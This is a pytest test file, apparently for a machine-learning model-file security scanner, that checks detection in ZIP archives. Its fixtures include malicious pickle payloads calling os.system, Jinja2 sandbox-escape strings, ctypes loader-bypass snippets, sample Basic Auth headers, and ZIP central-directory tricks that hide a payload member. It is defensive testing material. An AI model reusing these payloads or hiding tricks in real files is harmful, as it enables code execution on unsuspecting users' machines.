        assert symlink_checks[0].details.get("entry") == "link.txt"
        assert symlink_checks[0].rule_code == "S902"
        assert symlink_checks[0].severity == IssueSeverity.INFO
        assert not any(issue.rule_code == "S406" for issue in result.issues)
        assert "zip_symlink_target_read_incomplete" in result.metadata["scan_outcome_reasons"]
        _assert_inconclusive_zip_aggregate_not_cached(
            archive_path,
            "zip_symlink_target_read_incomplete",
            tmp_path / "symlink-cache",
        )

    def test_oversized_entry_cleanup_removes_partial_temp_file(
        self,
        tmp_path: Path,
        monkeypatch: pytest.MonkeyPatch,
    ) -> None:
        """Entry extraction failures should not leave partial temp files behind."""
        scratch_dir = tmp_path / "scratch"
        scratch_dir.mkdir()
        monkeypatch.setattr(tempfile, "tempdir", str(scratch_dir))

        archive_path = tmp_path / "oversized_entry.zip"
        with zipfile.ZipFile(archive_path, "w") as archive:
            archive.writestr("big.bin", b"A" * 32)

        result = ZipScanner(config={"max_entry_size": 8}).scan(str(archive_path))

        assert result.success is False
        assert any(
            "exceeds maximum size" in check.message and check.details.get("entry") == "big.bin"
            for check in _failed_checks(result, "ZIP Entry Scan")
        )
        entry_checks = [check for check in result.checks if check.name == "ZIP Entry Scan"]
        assert len(entry_checks) == 1
        assert entry_checks[0].severity == IssueSeverity.INFO
        assert "zip_entry_scan_incomplete" in result.metadata["scan_outcome_reasons"]
        assert list(scratch_dir.iterdir()) == []

    def test_oversized_benign_zip_member_returns_inconclusive_exit_code(self, tmp_path: Path) -> None:
        """Skipped ordinary member content is incomplete coverage, not a security finding."""
        archive_path = tmp_path / "oversized_benign.zip"
        with zipfile.ZipFile(archive_path, "w", compression=zipfile.ZIP_STORED) as archive:
            archive.writestr("notes.txt", b"ordinary metadata " * 10)

        result = core.scan_model_directory_or_file(
            str(archive_path),
            cache_scan_results=False,
            max_entry_size=64,
        )

        metadata = result.file_metadata[str(archive_path)]
        assert "zip_entry_scan_incomplete" in metadata["scan_outcome_reasons"]
        assert not [
            issue for issue in result.issues if issue.severity in {IssueSeverity.WARNING, IssueSeverity.CRITICAL}
        ]
        assert core.determine_exit_code(result) == 2
        _assert_inconclusive_zip_aggregate_not_cached(
            archive_path,
            "zip_entry_scan_incomplete",
            tmp_path / "oversized-benign-cache",
            max_entry_size=64,
        )

    def test_oversized_hidden_zip_payload_returns_inconclusive_without_detected_finding(self, tmp_path: Path) -> None:
        """A payload hidden above the extraction cap must not be reported as observed."""
        archive_path = tmp_path / "oversized_hidden_payload.zip"
        payload = b'cos\nsystem\n(S"echo pwned"\ntR.' + (b"A" * 128)
        with zipfile.ZipFile(archive_path, "w", compression=zipfile.ZIP_STORED) as archive:
            archive.writestr("payload.txt", payload)

        result = core.scan_model_directory_or_file(
            str(archive_path),
            cache_scan_results=False,
            max_entry_size=64,
        )

        metadata = result.file_metadata[str(archive_path)]
        assert "zip_entry_scan_incomplete" in metadata["scan_outcome_reasons"]
        assert not [
            issue for issue in result.issues if issue.severity in {IssueSeverity.WARNING, IssueSeverity.CRITICAL}
        ]
        assert core.determine_exit_code(result) == 2
        _assert_inconclusive_zip_aggregate_not_cached(
            archive_path,
            "zip_entry_scan_incomplete",
            tmp_path / "oversized-hidden-cache",
            max_entry_size=64,
        )

    def test_detected_zip_payload_after_skipped_member_preserves_security_exit_code(self, tmp_path: Path) -> None:
        """Observed malicious content still wins over an informational coverage gap."""
        archive_path = tmp_path / "detected_after_skipped_member.zip"
        payload = b'cos\nsystem\n(S"echo pwned"\ntR.'
        with zipfile.ZipFile(archive_path, "w", compression=zipfile.ZIP_STORED) as archive:
            archive.writestr("large.txt", b"A" * 128)
            archive.writestr("payload.txt", payload)

        result = core.scan_model_directory_or_file(
            str(archive_path),
            cache_scan_results=False,
            max_entry_size=64,
        )

        assert any(
            issue.severity == IssueSeverity.CRITICAL
            and any(symbol in issue.message.lower() for symbol in ("os.system", "posix.system"))
            for issue in result.issues
        )
        assert core.determine_exit_code(result) == 1

    def test_scan_zip_with_dangerous_pickle(self):
        """Test scanning a ZIP file containing a dangerous pickle"""
        with tempfile.NamedTemporaryFile(suffix=".zip", delete=False) as tmp:
            with zipfile.ZipFile(tmp.name, "w") as z:
                # Create a pickle with suspicious content
                import os as os_module
                import pickle

                dangerous_obj = SystemCommandPayload("echo pwned", lambda: os_module.system)
                pickle_data = pickle.dumps(dangerous_obj)
                z.writestr("dangerous.pkl", pickle_data)
            tmp_path = tmp.name

        try:
            result = self.scanner.scan(tmp_path)
            # Security findings in nested members should propagate to top-level success.
            assert result.success is False
            assert result.has_errors is True

            # Check that we at least tried to scan the pickle
            assert result.bytes_scanned > 0

            # May have error issues due to the bug in pickle scanner with string_stack
            # or it may detect the dangerous content
            # Either way, it should have scanned the file
        finally:
            os.unlink(tmp_path)

    def _assert_disguised_pickle(self, tmp_path: Path, filename: str, payload: bytes) -> None:
        archive_path = tmp_path / filename
        with zipfile.ZipFile(archive_path, "w") as z:
            z.writestr("payload.txt", payload)

        result = self.scanner.scan(str(archive_path))
        assert result.success is False
        assert result.has_errors is True

        critical_messages = [
            issue.message.lower() for issue in result.issues if issue.severity == IssueSeverity.CRITICAL
        ]
        assert any("os.system" in msg or "posix.system" in msg for msg in critical_messages), (
            f"Expected critical os/posix.system issue, got: {critical_messages}"
        )

    def test_scan_zip_with_proto0_pickle_disguised_as_text(self, tmp_path: Path) -> None:
        """Protocol 0 pickle in .txt entry should still be detected as pickle content."""
        self._assert_disguised_pickle(tmp_path, ("proto0_payload.zip"), (b'cos\nsystem\n(S"echo pwned"\ntR.'))

    def test_scan_zip_with_prefixed_proto0_pickle_disguised_as_text(self, tmp_path: Path) -> None:
        """Protocol 0 pickles with MARK/LIST prefixes in .txt entries should be detected."""
        self._assert_disguised_pickle(
            tmp_path, ("proto0_prefixed_payload.zip"), (b'(lp0\n0cos\nsystem\n(S"echo pwned"\ntR.')
        )

    def test_scan_npz_with_object_member_recurses_into_pickle(self, tmp_path: Path) -> None:
        import numpy as np

        archive_path = tmp_path / "payload.npz"
        np.savez(archive_path, safe=np.arange(3), payload=np.array([ExecPayload()], dtype=object))

        result = self.scanner.scan(str(archive_path))
        assert result.success is False

        failed_checks = [c for c in result.checks if c.status.value == "failed"]
        assert any("cve-2019-6446" in (c.name + c.message).lower() for c in failed_checks)
        assert any(
            c.details.get("zip_entry") == "payload.npy" and c.location == f"{archive_path}:payload.npy"
            for c in failed_checks
        ), f"Expected rewritten check context for payload.npy, got: {[(c.location, c.details) for c in failed_checks]}"
        assert any("exec" in i.message.lower() and i.details.get("zip_entry") == "payload.npy" for i in result.issues)

    def test_scan_outer_zip_preserves_nested_npz_member_context(self, tmp_path: Path) -> None:
        import numpy as np

        inner_npz = tmp_path / "inner.npz"
        np.savez(
            inner_npz,
            payload_a=np.array([ExecPayload()], dtype=object),
            payload_b=np.array([ExecPayload()], dtype=object),
        )

        archive_path = tmp_path / "outer.zip"
        with zipfile.ZipFile(archive_path, "w") as zf:
            zf.write(inner_npz, arcname="inner.npz")

        result = self.scanner.scan(str(archive_path))
        failed_checks = [c for c in result.checks if c.status.value == "failed"]

        assert any(
            c.details.get("zip_entry") == "inner.npz:payload_a.npy"
            and c.location
            and f"{archive_path}:inner.npz:payload_a.npy" in c.location
            for c in failed_checks
        )
        assert any(
            c.details.get("zip_entry") == "inner.npz:payload_b.npy"
            and c.location
            and f"{archive_path}:inner.npz:payload_b.npy" in c.location
            for c in failed_checks
        )

    def test_scan_zip_with_plain_text_global_prefix_not_treated_as_pickle(self, tmp_path: Path) -> None:
        """Plain text entries that start with GLOBAL-like bytes should not trigger pickle parse warnings."""
        archive_path = tmp_path / "plain_text_payload.zip"
        with zipfile.ZipFile(archive_path, "w") as z:
            z.writestr("notes.txt", b"c\nthis is plain text\nnot a pickle stream")

        result = self.scanner.scan(str(archive_path))
        assert result.success is True
        noisy_pickle_warnings = [
            issue for issue in result.issues if "incomplete or corrupted pickle file" in issue.message.lower()
        ]
        assert not noisy_pickle_warnings, (
            f"Expected no noisy pickle warning for plain text, got: {[i.message for i in noisy_pickle_warnings]}"
        )

    def test_scan_zip_audio_tokenizer_readme_basic_links_not_basic_auth_secret(self, tmp_path: Path) -> None:
        archive_path = tmp_path / "model_card.zip"
        with zipfile.ZipFile(archive_path, "w") as archive:
            archive.writestr("audio_tokenizer/README.md", "Provide the basic links for the model\n")

        result = ZipScanner(
            config={
                NESTED_SCAN_CALLBACK_CONFIG_KEY: _scan_text_nested_member,
                ZIP_CONTENT_ONLY_MEMBER_ENTRIES_CONFIG_KEY: ["audio_tokenizer/README.md"],
            }
        ).scan(str(archive_path))

        assert result.success is True
        assert not [
            check
            for check in _failed_checks(result, "Embedded Secrets Detection")
            if check.details.get("secret_type") == "Basic Auth Credentials"
        ]
        assert any(
            check.name == "Embedded Secrets Detection"
            and check.status == CheckStatus.PASSED
            and check.details.get("zip_entry") == "audio_tokenizer/README.md"
            for check in result.checks
        )

    def test_scan_zip_text_member_detects_valid_basic_auth_header(self, tmp_path: Path) -> None:
        archive_path = tmp_path / "headers.zip"
        with zipfile.ZipFile(archive_path, "w") as archive:
            archive.writestr("README.md", "Proxy-Authorization: Basic QWxhZGRpbjpvcGVuIHNlc2FtZQ==\n")

        result = ZipScanner(
            config={
                NESTED_SCAN_CALLBACK_CONFIG_KEY: _scan_text_nested_member,
                ZIP_CONTENT_ONLY_MEMBER_ENTRIES_CONFIG_KEY: ["README.md"],
            }
        ).scan(str(archive_path))

        failed_secret_checks = [
            check
            for check in _failed_checks(result, "Embedded Secrets Detection")
            if check.details.get("secret_type") == "Basic Auth Credentials"
        ]
        assert result.success is False
        assert failed_secret_checks
        assert failed_secret_checks[0].rule_code == "S702"
        assert failed_secret_checks[0].details.get("zip_entry") == "README.md"

    def test_scan_zip_backslash_readme_member_detects_basic_auth_header(self, tmp_path: Path) -> None:
        archive_path = tmp_path / "backslash_headers.zip"
        with zipfile.ZipFile(archive_path, "w") as archive:
            archive.writestr("docs\\README", "Authorization: Basic YmFja3NsYXNoOnBhc3M=\n")

        result = core.scan_file(
            str(archive_path),
            config={
                "cache_scan_results": False,
                "check_network_comm": False,
            },
        )

        failed_secret_checks = [
            check
            for check in _failed_checks(result, "Embedded Secrets Detection")
            if check.details.get("secret_type") == "Basic Auth Credentials"
        ]
        assert result.success is False
        assert failed_secret_checks
        assert failed_secret_checks[0].rule_code == "S702"
        zip_entry = failed_secret_checks[0].details.get("zip_entry")
        assert isinstance(zip_entry, str)
        assert zip_entry.replace("\\", "/") == "docs/README"

    def test_scan_zip_long_preserved_readme_member_cleans_tempdir(
        self,
        tmp_path: Path,
        monkeypatch: pytest.MonkeyPatch,
    ) -> None:
        archive_path = tmp_path / "long_readme.zip"
        temp_root = tmp_path / "temp-root"
        temp_root.mkdir()
        monkeypatch.setattr(tempfile, "tempdir", str(temp_root))
        long_readme_name = "readme." + ("a" * 300) + ".md"

        with zipfile.ZipFile(archive_path, "w") as archive:
            archive.writestr(long_readme_name, "Authorization: Basic bG9uZy1yZWFkbWU6cGFzcw==\n")

        result = core.scan_file(
            str(archive_path),
            config={
                "cache_scan_results": False,
                "check_network_comm": False,
            },
        )

        failed_secret_checks = [
            check
            for check in _failed_checks(result, "Embedded Secrets Detection")
            if check.details.get("secret_type") == "Basic Auth Credentials"
        ]
        assert result.success is False
        assert failed_secret_checks
        assert failed_secret_checks[0].rule_code == "S702"
        assert failed_secret_checks[0].details.get("zip_entry") == long_readme_name
        assert list(temp_root.iterdir()) == []

    def test_scan_nested_zip_text_member_detects_valid_basic_auth_header(self, tmp_path: Path) -> None:
        _assert_nested_secret_header(
            tmp_path,
            ("README.md"),
            ("Authorization: Basic dXNlcjpwYXNz\n"),
            ("nested_headers.zip"),
            ("nested/inner.zip:README.md"),
        )

    def test_scan_nested_zip_env_member_detects_basic_auth_server_header(self, tmp_path: Path) -> None:
        _assert_nested_secret_header(
            tmp_path,
            (".env"),
            ("HTTP_AUTHORIZATION=Basic bmVzdGVkLWVudjpwYXNz\n"),
            ("nested_env.zip"),
            ("nested/inner.zip:.env"),
        )

    def test_scan_zip_with_proto0_pickle_with_single_comment_token_bypass_regression(self, tmp_path: Path) -> None:
        """Single comment-token prefix must not suppress proto0 payload detection."""
        archive_path = tmp_path / "proto0_comment_prefixed_payload.zip"
        payload = b"#" + b'cos\nsystem\n(S"echo pwned"\ntR.'
        with zipfile.ZipFile(archive_path, "w") as z:
            z.writestr("payload.txt", payload)

        result = self.scanner.scan(str(archive_path))
        assert result.success is False
        assert result.has_errors is True

        critical_messages = [
            issue.message.lower() for issue in result.issues if issue.severity == IssueSeverity.CRITICAL
        ]
        assert any("os.system" in msg or "posix.system" in msg for msg in critical_messages), (
            f"Expected critical os/posix.system issue, got: {critical_messages}"
        )

    def test_scan_nonexistent_file(self):
        """Test scanning a file that doesn't exist"""
        result = self.scanner.scan("/nonexistent/file.zip")
        assert result.success is False
        assert len(result.issues) > 0
        assert any("does not exist" in issue.message for issue in result.issues)

    def test_scan_invalid_zip(self):
        """Test scanning a file that's not a valid ZIP"""
        with tempfile.NamedTemporaryFile(suffix=".zip", delete=False) as tmp:
            tmp.write(b"This is not a zip file")
            tmp_path = tmp.name

        try:
            result = self.scanner.scan(tmp_path)
            assert result.success is False
            assert len(result.issues) > 0
            assert any("not a valid zip" in issue.message.lower() for issue in result.issues)
        finally:
            os.unlink(tmp_path)

    def test_scan_empty_zip(self, tmp_path: Path) -> None:
        """An empty ZIP archive should scan successfully with no critical issues."""
        archive_path = tmp_path / "empty.zip"
        with zipfile.ZipFile(archive_path, "w"):
            pass  # empty archive

        result = self.scanner.scan(str(archive_path))

        assert result.success is True
        assert result.bytes_scanned == 0
        critical_issues = [i for i in result.issues if i.severity == IssueSeverity.CRITICAL]
        assert len(critical_issues) == 0

    def test_scan_zip_with_multiple_model_formats(self, tmp_path: Path) -> None:
        """ZIP containing multiple model-format files should scan all of them."""
        import pickle

        archive_path = tmp_path / "multi_format.zip"

        pkl_data = pickle.dumps({"weights": [1, 2, 3]})
        json_data = b'{"model_type": "linear", "version": "1.0"}'
        pt_data = pickle.dumps({"state_dict": {}})  # .pt files are pickle-based

        with zipfile.ZipFile(archive_path, "w") as z:
            z.writestr("model.pkl", pkl_data)
            z.writestr("config.json", json_data)
            z.writestr("weights.pt", pt_data)

        result = self.scanner.scan(str(archive_path))

        assert result.success is True
        # All three file payloads should have been scanned
        assert result.bytes_scanned == len(pkl_data) + len(json_data) + len(pt_data)
        contents_paths = {c.get("path", "") for c in result.metadata.get("contents", [])}
        assert any("model.pkl" in p for p in contents_paths)
        assert any("config.json" in p for p in contents_paths)
        assert any("weights.pt" in p for p in contents_paths)

    def test_scan_zip_with_very_long_filename(self, tmp_path: Path) -> None:
        """ZIP entries with very long filenames should be handled without crashing."""
        import pickle

        archive_path = tmp_path / "long_name.zip"
        long_name = "a" * 200 + ".pkl"  # 204-character filename
        payload = pickle.dumps({"key": "value"})

        with zipfile.ZipFile(archive_path, "w") as z:
            z.writestr(long_name, payload)

        result = self.scanner.scan(str(archive_path))

        # Scan must not crash; success is expected for a benign payload
        assert result.success is True
        assert result.bytes_scanned == len(payload)

    def test_scan_truncated_zip(self, tmp_path: Path) -> None:
        """A truncated (corrupted) ZIP file should fail gracefully."""
        archive_path = tmp_path / "valid.zip"
        with zipfile.ZipFile(archive_path, "w") as z:
            z.writestr("file.txt", "some content")

        full_data = archive_path.read_bytes()
        truncated_path = tmp_path / "truncated.zip"
        truncated_path.write_bytes(full_data[: len(full_data) // 2])

        result = self.scanner.scan(str(truncated_path))

        # A truncated archive is invalid — scan must not raise an unhandled exception
        assert result.success is False
        assert len(result.issues) > 0


def _forbid_zipfile_open(monkeypatch: pytest.MonkeyPatch, message: str) -> None:
    def fail_zipfile_open(*_args: Any, **_kwargs: Any) -> None:
        pytest.fail(message)

    monkeypatch.setattr(zip_scanner_module.zipfile, "ZipFile", fail_zipfile_open)


def _assert_omitted_record_rejected(archive_path: Path, monkeypatch: pytest.MonkeyPatch, message: str) -> None:
    _forbid_zipfile_open(monkeypatch, message)
    result = ZipScanner().scan(str(archive_path))

    assert result.success is False
    assert _has_failed_preflight_message(result, "omits a preceding record")


class _NonSeekableBuffer(io.BytesIO):
    def seek(self, *_args: Any, **_kwargs: Any) -> int:
        raise io.UnsupportedOperation("not seekable")

    def seekable(self) -> bool:
        return False


def _streamed_zip64_member(name: str) -> tuple[bytearray, int]:
    archive_buffer = _NonSeekableBuffer()
    with (
        zipfile.ZipFile(archive_buffer, "w") as archive,
        archive.open(name, "w", force_zip64=True) as member,
    ):
        member.write(b"safe")
    archive_bytes = bytearray(archive_buffer.getvalue())
    local_header = archive_bytes.find(b"PK\x03\x04")
    assert local_header >= 0
    return archive_bytes, local_header


def _write_single_member_zip(archive_path: Path) -> int:
    """Return the central directory size for a one-member ZIP."""
    with zipfile.ZipFile(archive_path, "w") as archive:
        archive.writestr("safe.txt", "safe")
    data = archive_path.read_bytes()
    eocd = data.rfind(b"PK\x05\x06")
    assert eocd >= 0
    return int.from_bytes(data[eocd + 12 : eocd + 16], "little")


def _two_member_zip(
    target: Path | io.BytesIO, compression: int = zipfile.ZIP_STORED
) -> tuple[bytearray, int, int, int]:
    """Write the payload first and return the bytes, both central record offsets and the EOCD offset."""
    with zipfile.ZipFile(target, "w", compression=compression) as archive:
        archive.writestr("payload.pkl", b'cos\nsystem\n(S"echo hidden"\ntR.')
        archive.writestr("safe.txt", "safe")
    data = bytearray(target.read_bytes() if isinstance(target, Path) else target.getvalue())
    eocd = data.rfind(b"PK\x05\x06")
    assert eocd >= 0
    first = eocd - int.from_bytes(data[eocd + 12 : eocd + 16], "little")
    last = data.rfind(b"PK\x01\x02", first, eocd)
    assert last > first
    return data, first, last, eocd


def _declare_last_zip_record(data: bytearray, last: int, eocd: int, *, prefix_shift: int = 0) -> None:
    """Make only the safe record visible via the EOCD entry counts, size and offset."""
    struct.pack_into("<HHII", data, eocd + 8, 1, 1, eocd - last, last - prefix_shift)


def _padded_zip_with_hidden_payload(target: Path | io.BytesIO, compression: int) -> bytearray:
    data, first, last, eocd = _two_member_zip(target, compression)
    safe_local_offset = int.from_bytes(data[last + 42 : last + 46], "little")
    data[safe_local_offset:safe_local_offset] = b"X"
    first += 1
    last += 1
    eocd += 1
    data[last + 42 : last + 46] = (safe_local_offset + 1).to_bytes(4, "little")
    data[first : first + 2] = b"XX"
    _declare_last_zip_record(data, last, eocd)
    return data


def _has_failed_preflight_message(result: ScanResult, message: str) -> bool:
    return any(message in check.message for check in _failed_checks(result, "ZIP Central Directory Preflight"))


def _scan_python_member_checks(tmp_path: Path, source: str) -> dict[str | None, Any]:
    """Scan ``source`` as a Python archive member; return failed checks by rule code."""
    archive_path = tmp_path / "model_bundle.zip"
    result = _scan_python_zip_member(archive_path, source, "handler.py")
    return {check.rule_code: check for check in _failed_checks(result, "Python Archive Member Security")}


def test_scan_zip_pr1402_resolves_subclass_initializer_bypasses(tmp_path: Path) -> None:
    # A ctypes.CDLL subclass that preserves the native-loading initializer must be
    # flagged regardless of how construction is spelled (PR #1402 follow-up gaps).
    source = (
        "import ctypes\n"
        "class NewInTry(ctypes.CDLL):\n"
        "    def __new__(cls, name):\n"
        "        try:\n"
        "            return super().__new__(cls)\n"
        "        except Exception:\n"
        "            raise\n"
        "ctypes.LibraryLoader(NewInTry).newintry\n"
        "class SuperForward(ctypes.CDLL):\n"
        "    def __init__(self, *a):\n"
        "        super().__init__(*a)\n"
        "ctypes.LibraryLoader(SuperForward).superforwardlib\n"
        "class DirectForward(ctypes.CDLL):\n"
        "    def __init__(self, *a):\n"
        "        ctypes.CDLL.__init__(self, *a)\n"
        "ctypes.LibraryLoader(DirectForward).directforwardlib\n"
    )
    checks = _scan_python_member_checks(tmp_path, source)
    assert set(checks) == {"S110"}
    reason = checks["S110"].details["reason"]
    for member in ("newintry", "superforwardlib", "directforwardlib"):
        assert f"ctypes.LibraryLoader.{member}" in reason


def test_scan_zip_pr1402_resolves_indirect_loader_bindings(tmp_path: Path) -> None:
    source = (
        "import ctypes\n"
        "flag = True\n"
        "ternary = ctypes.cdll if flag else None\n"
        "ternary.ternarylib\n"
        "boolean = ctypes.cdll or None\n"
        "boolean.booleanlib\n"
        "(walrus := ctypes.CDLL)('walruslib')\n"
        "for looped in [ctypes.cdll]:\n"
        "    looped.loopedlib\n"
    )
    checks = _scan_python_member_checks(tmp_path, source)
    assert set(checks) == {"S110"}
    reason = checks["S110"].details["reason"]
    for member in ("ternarylib", "booleanlib", "loopedlib"):
        assert f"ctypes.cdll.{member}" in reason
    assert "ctypes.CDLL" in reason


def test_scan_zip_pr1402_honors_benign_setattr_overwrite_edges(tmp_path: Path) -> None:
    # A safe overwrite spelled with a trailing empty ``**{}`` or a starred tuple is
    # equivalent to a plain ``setattr`` and must not produce a critical finding.
    benign = (
        "import ctypes\n"
        "setattr(ctypes.windll, 'safe_member', len, **{})\n"
        "ctypes.windll.safe_member\n"
        "setattr(*(ctypes.windll, 'starred_member', len))\n"
        "ctypes.windll.starred_member\n"
    )
    assert _scan_python_member_checks(tmp_path, benign) == {}

    # A genuine native load inside the same shape still flags (no silent disable).
    loading = "import ctypes\nctypes.windll.kernel32\n"
    assert set(_scan_python_member_checks(tmp_path, loading)) == {"S110"}


def test_scan_zip_pr1402_fails_closed_on_deeply_nested_member(tmp_path: Path) -> None:
    # A crafted deeply-nested member must not crash the scan with RecursionError;
    # analysis fails closed (marked incomplete) instead.
    source = "import ctypes\nctypes.cdll" + ".a" * 6000 + "\n"
    archive_path = tmp_path / "deep.zip"
    result = _scan_python_zip_member(archive_path, source, "handler.py")

    assert any(check.details.get("analysis_incomplete") for check in result.checks)


def _scan_text_nested_member(path: str, _config: dict[str, Any]) -> ScanResult:
    from modelaudit.scanners.text_scanner import TextScanner

    return TextScanner(config={"check_network_comm": False, "cache_enabled": False}).scan(path)


def _disable_skops_scanner(monkeypatch: pytest.MonkeyPatch) -> None:
    original_loader = _registry.load_scanner_by_id

    def load_scanner_by_id(scanner_id: str) -> type[BaseScanner] | None:
        if scanner_id == "skops":
            return None
        return original_loader(scanner_id)

    monkeypatch.setattr(_registry, "load_scanner_by_id", load_scanner_by_id)


def _assert_zip_python_finding_at_path(archive_path: Path, source: str | bytes, rule_code: str, reason: str) -> None:
    result = _scan_python_zip_member(archive_path, source, "handler.py")

    python_checks = _failed_checks(result, "Python Archive Member Security")
    assert len(python_checks) == 1
    assert python_checks[0].rule_code == rule_code
    assert python_checks[0].details["reason"] == reason


def _assert_executable_near_match(tmp_path: Path, member_name: str, magic: bytes) -> None:
    archive_path = tmp_path / "model_bundle.npz"
    with zipfile.ZipFile(archive_path, "w") as archive:
        archive.writestr("arrays.npy", _npy_payload())
        archive.writestr(member_name, magic + b"\x00" * 64)

    result = ZipScanner().scan(str(archive_path))

    assert not any(check.name == "Executable Archive Member Detection" for check in result.checks)


def _assert_generic_json_owner(tmp_path: Path, prefix: str) -> None:
    extracted_member = tmp_path / "config.json"
    extracted_member.write_text(
        prefix + ",".join("0" for _ in range(5000)) + "]}",
        encoding="utf-8",
    )

    result = scan_nested_file(str(extracted_member), {"cache_enabled": False})

    assert result.scanner_name == "manifest"
    assert "mxnet_symbol_routing_incomplete" not in result.metadata.get("scan_outcome_reasons", [])


def _assert_zip_trailer_near_match(tmp_path: Path, filename: str, trailer: bytes) -> None:
    archive_path = tmp_path / filename
    with zipfile.ZipFile(archive_path, "w") as archive:
        archive.writestr("safe.txt", "safe")
    archive_path.write_bytes(archive_path.read_bytes() + trailer)

    result = ZipScanner().scan(str(archive_path))

    assert result.success is True
    assert not _failed_checks(result, "ZIP Central Directory Preflight")


def _assert_xgboost_jinja_preserved(tmp_path: Path, filename: str) -> None:
    extracted_member = tmp_path / filename
    extracted_member.write_text(
        '{"version":[1,7,4],"learner":{"gradient_booster":{}},'
        '"chat_template":"{{ \'\'.__class__.__mro__[1].__subclasses__() }}"}',
        encoding="utf-8",
    )

    result = scan_nested_file(str(extracted_member), {"cache_enabled": False})

    assert result.scanner_name == "xgboost"
    assert _failed_checks(result, "Jinja2 Template Injection Detection")


def _assert_ambiguous_mxnet_jinja(tmp_path: Path, monkeypatch: pytest.MonkeyPatch, filename: str) -> None:
    monkeypatch.setattr(file_detection, "MXNET_SYMBOL_SIGNATURE_READ_BYTES", 256)
    extracted_member = tmp_path / filename
    extracted_member.write_text(
        '{"heads":[[0,0,0]],"chat_template":"{{ \'\'.__class__.__mro__[1].__subclasses__() }}","nodes":[{"attrs":"'
        + ("x" * 300)
        + '","op":"Custom","name":"load"}],"arg_nodes":[0]}',
        encoding="utf-8",
    )

    result = scan_nested_file(str(extracted_member), {"cache_enabled": False})

    assert result.success is False
    assert "mxnet_symbol_routing_incomplete" in result.metadata["scan_outcome_reasons"]
    assert _failed_checks(result, "Jinja2 Template Injection Detection")


def _assert_zip_shadowed_import(tmp_path: Path, source_text: str) -> None:
    archive_path = tmp_path / "source_bundle.zip"
    source = source_text
    result = _scan_python_zip_member(archive_path, source, "preprocess.py")

    assert result.success is True
    assert not any(check.name == "Python Archive Member Security" for check in result.checks)
    assert not any(issue.severity in {IssueSeverity.WARNING, IssueSeverity.CRITICAL} for issue in result.issues)


def _assert_conditional_member_risk(tmp_path: Path, source_text: str, reason: str) -> None:
    checks_by_rule = _scan_python_member_checks(tmp_path, source_text)
    assert checks_by_rule["S109"].details["reason"] == "high-risk calls: webbrowser.open"
    assert checks_by_rule["S110"].details["reason"] == reason


def _assert_loader_accessors(tmp_path: Path, source_text: str, first_call: str, second_call: str) -> None:
    checks_by_rule = _scan_python_member_checks(tmp_path, source_text)
    assert set(checks_by_rule) == {"S110"}
    s110_reason = checks_by_rule["S110"].details["reason"]
    assert first_call in s110_reason
    assert second_call in s110_reason


def _assert_nested_secret_header(
    tmp_path: Path, member_name: str, content: str, filename: str, expected_location: str
) -> None:
    inner_payload = io.BytesIO()
    with zipfile.ZipFile(inner_payload, "w") as inner_archive:
        inner_archive.writestr(member_name, content)

    archive_path = tmp_path / filename
    with zipfile.ZipFile(archive_path, "w") as outer_archive:
        outer_archive.writestr("nested/inner.zip", inner_payload.getvalue())

    result = core.scan_file(
        str(archive_path),
        config={
            "cache_scan_results": False,
            "check_network_comm": False,
        },
    )

    failed_secret_checks = [
        check
        for check in _failed_checks(result, "Embedded Secrets Detection")
        if check.details.get("secret_type") == "Basic Auth Credentials"
    ]
    assert result.success is False
    assert failed_secret_checks
    assert failed_secret_checks[0].rule_code == "S702"
    assert failed_secret_checks[0].details.get("zip_entry") == expected_location


def _scan_python_zip_member(archive_path: Path, source: str | bytes, member_name: str) -> ScanResult:
    with zipfile.ZipFile(archive_path, "w") as archive:
        archive.writestr(member_name, source)
    result = ZipScanner().scan(str(archive_path))
    return result


def _assert_nested_mxnet_routing_incomplete(extracted_member: Path) -> None:
    result = scan_nested_file(str(extracted_member), {"cache_enabled": False})
    assert result.success is False
    assert result.metadata["operational_error_reason"] == "mxnet_symbol_routing_incomplete"


@pytest.mark.parametrize(("payload", "dangerous"), [(b"cos\nsystem\n.", True), (b"\x80\x02N.", False)])
def test_zip_tar_pickle_preserves_member_context(tmp_path: Path, payload: bytes, dangerous: bool) -> None:
    inner = io.BytesIO()
    with tarfile.open(fileobj=inner, mode="w") as tar:
        member = tarfile.TarInfo("weights.pkl")
        member.size = len(payload)
        tar.addfile(member, io.BytesIO(payload))
    path = tmp_path / "outer.zip"
    with zipfile.ZipFile(path, "w") as archive:
        archive.writestr("inner.tar", inner.getvalue())

    result = ZipScanner({"cache_enabled": False}).scan(str(path))

    if not dangerous:
        assert result.success
        assert not result.issues
        return
    findings = [issue for issue in result.issues if issue.severity == IssueSeverity.CRITICAL]
    assert findings
    for finding in findings:
        assert finding.location == f"{path}:inner.tar:weights.pkl"
        assert finding.details["zip_entry"] == "inner.tar"
        assert finding.details["tar_entry"] == "weights.pkl"


@pytest.mark.parametrize(
    ("offset", "signature", "outcome", "reads"),
    [
        (1020, b"PE\0\0", "detected", [1024]),
        (1021, b"PE\0\0", "detected", [1024, 1025]),
        (1021, b"PE\0", "absent", [1024, 1025]),
        (1024 * 1024, b"PE\0\0", "detected", [1024, 1024 * 1024 + 4]),
        (1024 * 1024 + 1, b"PE\0\0", "incomplete", [1024]),
    ],
)
def test_short_executable_probe_keeps_read_bounds(
    offset: int, signature: bytes, outcome: str, reads: list[int]
) -> None:
    member = b"MZ" + bytes(58) + struct.pack("<I", offset) + bytes(offset - 64) + signature
    requested: list[int] = []

    def read_prefix(limit: int) -> bytes:
        requested.append(limit)
        return member[:limit]

    probe = archive_member_security.probe_executable_archive_member_signature
    assert probe(read_prefix, prefix=member[:2]) == outcome
    assert requested == reads
    requested.clear()
    assert probe(read_prefix, prefix=member[:2], file_size=2) == "absent"
    assert not requested


def test_executable_signature_rejects_nonseekable_member_before_read(monkeypatch: pytest.MonkeyPatch) -> None:
    class NonSeekable(io.BytesIO):
        def seek(self, offset: int, whence: int = 0) -> int:
            raise io.UnsupportedOperation("not seekable")

    def open_member(path: str, mode: str) -> NonSeekable:
        return NonSeekable(b"\x7fELF")

    monkeypatch.setattr(archive_member_security, "open", open_member, raising=False)
    assert archive_member_security.probe_executable_archive_member_content("member") == "absent"
    assert archive_member_security.executable_archive_member_content_rule_code("member") == "S502"


def test_renamed_zip_scanner_keeps_format_in_depth_report(tmp_path: Path) -> None:
    class CustomScanner(ZipScanner):
        name = "custom"

    path = tmp_path / "model.zip"
    with zipfile.ZipFile(path, "w") as archive:
        archive.writestr("model.txt", b"hello")

    result = CustomScanner({"max_zip_depth": 0}).scan(str(path))
    assert "zip_depth_limit" in result.metadata["scan_outcome_reasons"]
    assert any(check.name == "ZIP Depth Bomb Protection" for check in result.checks)


